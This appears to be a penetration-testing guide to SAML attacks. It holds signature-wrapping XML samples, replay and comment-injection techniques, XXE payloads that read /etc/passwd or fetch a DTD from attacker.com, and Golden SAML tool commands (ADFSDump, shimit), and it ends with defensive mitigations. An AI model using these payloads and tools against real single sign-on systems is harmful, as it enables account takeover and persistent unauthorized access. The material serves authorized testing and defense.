# SAML Attacks

> **OWASP Mapping:** WSTG-ATHN-01 — Testing for Credentials Transported over an Encrypted Channel
> **OWASP Top 10:** A07:2021 — Identification and Authentication Failures
> **CWE:** CWE-287
> **Detection Risk:** Low
> **Impact Risk:** Critical

---

## Strategic Overview

Security Assertion Markup Language (SAML) remains a cornerstone of enterprise single sign-on, particularly in B2B and legacy enterprise environments. Unlike modern OAuth/OIDC flows, SAML relies on XML-based assertions exchanged between Identity Providers (IdPs) and Service Providers (SPs). The XML foundation introduces an entire class of attacks -- signature wrapping, XML external entities, assertion manipulation -- that have no equivalent in JSON-based protocols.

Detection risk is low because SAML attacks exploit the complexity of XML signature validation, a process that is notoriously difficult to implement correctly. A valid-looking SAML response with a manipulated assertion passes through most logging and monitoring systems without raising alerts.

---

## Technical Deep-Dive

### SAML Flow Overview

**SP-Initiated Flow (Most Common):**

```
1. User accesses SP resource (https://app.target.com/dashboard)
2. SP generates AuthnRequest, redirects user to IdP
3. User authenticates at IdP
4. IdP generates SAML Response containing Assertion
5. IdP redirects user back to SP with SAML Response (via POST binding)
6. SP validates signature, extracts identity from Assertion
7. SP creates session, grants access
```

**IdP-Initiated Flow:**

```
1. User authenticates at IdP portal
2. User clicks application link
3. IdP sends SAML Response directly to SP's ACS URL
4. SP validates and creates session
Attack surface: no AuthnRequest to bind the response to, replay risk is higher
```

**Key SAML Components:**

```xml
<samlp:Response>
  <saml:Assertion>
    <saml:Issuer>https://idp.target.com</saml:Issuer>
    <ds:Signature>
      <!-- XML Digital Signature -->
    </ds:Signature>
    <saml:Subject>
      <saml:NameID>admin@target.com</saml:NameID>
    </saml:Subject>
    <saml:Conditions NotBefore="..." NotOnOrAfter="...">
      <saml:AudienceRestriction>
        <saml:Audience>https://app.target.com</saml:Audience>
      </saml:AudienceRestriction>
    </saml:Conditions>
    <saml:AttributeStatement>
      <saml:Attribute Name="role">
        <saml:AttributeValue>user</saml:AttributeValue>
      </saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>
```

### XML Signature Wrapping (XSW) Attacks

XSW attacks exploit the disconnect between which XML element is signed and which element the application processes. The signature remains valid because it still covers the original element, but the application extracts identity from a different, unsigned element.

**XSW Attack Principle:**

```
Original: <Response> contains <Assertion> with valid <Signature>
Attack:   Move signed <Assertion> to a location where it is still
          valid for signature verification, but inject a new
          unsigned <Assertion> in the position the application reads
```

**11 XSW Variants:**

**XSW1 -- Duplicate Assertion in Response:**
```xml
<samlp:Response>
  <saml:Assertion ID="evil">  <!-- Unsigned, processed by SP -->
    <saml:Subject>
      <saml:NameID>admin@target.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
  <saml:Assertion ID="legit">  <!-- Signed, verified but not used -->
    <ds:Signature>...</ds:Signature>
    <saml:Subject>
      <saml:NameID>user@target.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

**XSW2 -- Signed Assertion Moved to Extensions:**
```xml
<samlp:Response>
  <saml:Assertion ID="evil">  <!-- Processed -->
    <saml:Subject>
      <saml:NameID>admin@target.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
  <samlp:Extensions>
    <saml:Assertion ID="legit">  <!-- Signed, hidden in Extensions -->
      <ds:Signature>...</ds:Signature>
    </saml:Assertion>
  </samlp:Extensions>
</samlp:Response>
```

**XSW3 -- Evil Assertion Before Signed Assertion:**
The evil assertion is placed as the first child of the Response. Some parsers use the first Assertion found.

**XSW4 -- Evil Assertion Wraps Signed Assertion:**
```xml
<samlp:Response>
  <saml:Assertion ID="evil">
    <saml:Subject><saml:NameID>admin@target.com</saml:NameID></saml:Subject>
    <saml:Assertion ID="legit">
      <ds:Signature>...</ds:Signature>
      <saml:Subject><saml:NameID>user@target.com</saml:NameID></saml:Subject>
    </saml:Assertion>
  </saml:Assertion>
</samlp:Response>
```

**XSW5-XSW8** involve variations of moving the signed content into different XML locations (Object elements within the Signature, detached signatures, nested Signature elements).

**XSW9-XSW11** target the NameID specifically, injecting a modified NameID while preserving the signed structure around it.

**Burp SAML Raider for XSW:**

1. Install SAML Raider extension
2. Intercept SAML Response in Proxy
3. SAML Raider tab displays decoded XML
4. Use the "XSW Attacks" dropdown to automatically generate all 11 variants
5. Send each variant and observe if authentication succeeds with the injected identity

### Assertion Replay Attacks

SAML assertions should be single-use and time-bound. If the SP does not track used assertions:

```
1. Capture a valid SAML Response (via Burp Proxy or network interception)
2. Wait for the original session to be established
3. Submit the same SAML Response to the SP's ACS URL in a new session
4. If the SP creates a new session, replay is successful
```

**Testing:**
- Replay the assertion immediately (same-time replay)
- Replay after the session expires (delayed replay)
- Check `NotOnOrAfter` and `NotBefore` conditions -- if not validated, replay window is unlimited
- Verify if `InResponseTo` is checked (binds response to original request)
- Test if assertion ID is tracked in a used-assertions database

### Comment Injection in NameID

XML comments within the NameID element can cause parsing discrepancies:

```xml
<!-- The SP might parse this differently than what was signed -->
<saml:NameID>admin@target.com<!--.evil.com--></saml:NameID>
```

**How it works:**
- Signature verification processes the full canonical XML (including comment content for some canonicalization methods)
- The application extracts the text content, which may or may not include comments
- Different XML parsers handle this differently, creating a mismatch

**Practical Example:**

```xml
<!-- Original signed NameID -->
<saml:NameID>user@target.com</saml:NameID>

<!-- Injected comment -->
<saml:NameID>admin@target.com<!-- -->user@target.com</saml:NameID>
```

Some parsers return "admin@target.com" (first text node), others return the full concatenated text. If the signature uses exclusive canonicalization that strips comments, the signature remains valid over the original text while the application reads the injected value.

### SAML Response Manipulation

**Removing the Signature Entirely:**

```xml
<!-- Original: signed response -->
<samlp:Response>
  <ds:Signature>...</ds:Signature>
  <saml:Assertion>...</saml:Assertion>
</samlp:Response>

<!-- Modified: signature removed -->
<samlp:Response>
  <saml:Assertion>
    <saml:Subject>
      <saml:NameID>admin@target.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

If the SP does not require signatures (misconfiguration), the unsigned assertion is accepted.

**Modifying Unsigned Portions:**

Even when signatures are enforced, portions of the SAML Response outside the signed element may be processed:

- Response-level attributes (Destination, InResponseTo)
- Assertion conditions (Audience, time bounds)
- Attribute statements if only the core assertion is signed

### XXE via SAML Request/Response

SAML uses XML, making it a potential vector for XML External Entity injection:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<samlp:AuthnRequest>
  <saml:Issuer>&xxe;</saml:Issuer>
</samlp:AuthnRequest>
```

**Blind XXE via Out-of-Band:**

```xml
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "https://attacker.com/evil.dtd">
  %xxe;
]>
```

**Testing Points:**
- AuthnRequest (sent to IdP -- test on test/dev IdPs)
- SAML Response (sent to SP -- more realistic target)
- LogoutRequest
- ArtifactResolve messages

### Certificate Confusion Attacks

**Self-Signed Certificate Acceptance:**

If the SP does not properly validate the IdP's signing certificate:

1. Generate a self-signed certificate
2. Sign a SAML assertion with the attacker's private key
3. Include the attacker's certificate in the SAML Response (within `<ds:KeyInfo>`)
4. If the SP uses the embedded certificate for verification without checking against a trusted store, the forged assertion is accepted

**Certificate Rollover Abuse:**

During certificate rotation, SPs may temporarily accept both old and new certificates. If the old private key is compromised (or was weak), assertions signed with the old key remain accepted.

### Golden SAML

Golden SAML is the ultimate SAML attack: forging arbitrary assertions using the IdP's stolen signing key.

**Prerequisites:**
- Access to the IdP's SAML signing private key
- Knowledge of the IdP entity ID and SP configuration

**Attack:**

```
1. Extract SAML signing key from IdP (e.g., AD FS DKM container, Azure AD Connect)
2. Construct arbitrary SAML assertions for any user
3. Sign with the stolen private key
4. Submit to any SP that trusts the IdP
5. Gain access as any user to any application in the federation
```

**Golden SAML is persistent:** The signing key does not rotate with password changes or MFA resets. It provides indefinite access until the key is rotated and all SPs are updated.

**Tool Usage:**

```bash
# ADFSDump to extract AD FS signing certificate
ADFSDump.exe /domain:target.com

# shimit for Golden SAML
python shimit.py -idp https://sts.target.com -sp https://app.target.com \
  -cert adfs_cert.pem -key adfs_key.pem -u admin@target.com
```

### SAML Raider Workflow in Burp

1. **Intercept SAML traffic:** Enable Proxy intercept, navigate to SSO-enabled application
2. **Identify SAML messages:** SAML Raider highlights SAML requests/responses in Proxy history
3. **Decode assertions:** Switch to SAML Raider tab to view decoded XML
4. **Certificate analysis:** SAML Raider extracts and displays signing certificates
5. **XSW attacks:** Use the attack dropdown to generate all 11 XSW variants
6. **Signature manipulation:** Remove signatures, modify signed content, re-sign with attacker certificate
7. **Replay testing:** Re-send captured assertions to the ACS URL

---

## Detection & Mitigation Awareness

Defenders monitor for:
- SAML assertions from unexpected issuers
- Assertions with modified or missing signatures
- Replay of previously used assertion IDs
- XXE patterns in SAML XML content
- Certificate mismatches between expected and received

**Well-implemented SAML defenses:**
- Validate both Response and Assertion signatures
- Pin the IdP signing certificate (do not accept embedded certificates)
- Track used assertion IDs to prevent replay
- Enforce `NotOnOrAfter` and `NotBefore` time conditions
- Disable external entity processing in XML parsers
- Validate `InResponseTo` binding (SP-initiated flows)
- Use exclusive canonicalization (C14N) consistently

---

## Cross-References

- [OAuth/OIDC Attacks](oauth-oidc-attacks.md) -- Alternative federated authentication
- [JWT Attacks](jwt-attacks.md) -- Token manipulation parallels
- [SSO Attacks](sso-attacks.md) -- SAML within SSO architecture
- [Session Management](session-management.md) -- Post-SAML session handling

---

## References

- OWASP Testing Guide: WSTG-ATHN-01
- On Breaking SAML: Be Whoever You Want to Be (USENIX Security 2012)
- SAML Raider Documentation: https://github.com/SAMLRaider/SAMLRaider
- CyberArk: Golden SAML Attack
- Duo Labs: The Beer Drinker's Guide to SAML
- OWASP SAML Security Cheat Sheet
- W3C XML Signature Wrapping Attacks
- shimit: Golden SAML Tool
